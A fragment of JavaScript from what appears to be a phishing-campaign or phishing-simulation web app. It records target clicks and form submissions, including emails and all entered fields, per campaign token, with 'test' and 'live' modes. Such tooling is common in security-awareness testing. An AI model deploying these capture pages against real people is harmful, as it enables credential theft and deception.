  recordEvent({type:'click',pageSlug:p.slug,pageId:p.id,mode:c.mode,campaignId:c.id,targetToken:token,email:t.email});
  renderPublicPage(p.slug,token);
}
function successBlock(t,b){
  return '<div class="center" style="text-align:center"><div class="card"><div style="font-size:34px;color:#2E7D57">✓</div><h2 class="serif" style="font-size:26px;margin:8px 0 6px">'+esc(t)+'</h2><p class="muted small" style="margin:0">'+esc(b)+'</p></div></div>';
}
function renderSubmitLanding(token){
  var t=targetByToken(token);var c=t?getCampaign(t.campaignId):null;var p=c?getPage(c.pageId):null;
  var s=SUCCESS[(p&&p.successVariant)||'thanks']||SUCCESS.thanks;
  publicShell(successBlock(s.t,s.b));
}
function handleSubmit(p,email,token,fields){
  var c=null;if(token){var t=targetByToken(token);if(t)c=getCampaign(t.campaignId)}
  var mode=(p.mode==='live')?'live':(c?c.mode:'test');
  recordEvent({type:'submit',pageSlug:p.slug,pageId:p.id,mode:mode,campaignId:c?c.id:null,targetToken:token||null,email:email,fields:fields||{}});
  toast('Recorded · '+mode);
  var next=(p.onSubmit==='next'&&p.nextPageId)?getPage(p.nextPageId):null;
  if(next){renderPublicPage(next.slug,token);return}
  var s=SUCCESS[p.successVariant]||SUCCESS.thanks;
  publicShell(successBlock(s.t,s.b));
}
window.addEventListener('message',function(ev){
  if(!ev.data||!ev.data.wm)return;
  if(window.__wmOnSubmit)window.__wmOnSubmit(ev.data.email||'');
});

/* ---------- boot ---------- */
window.addEventListener('hashchange',render);
load();
if(route()==='/logout'){DB.session=false;sessionStorage.removeItem('wm_session');go('/');}
render();
})();
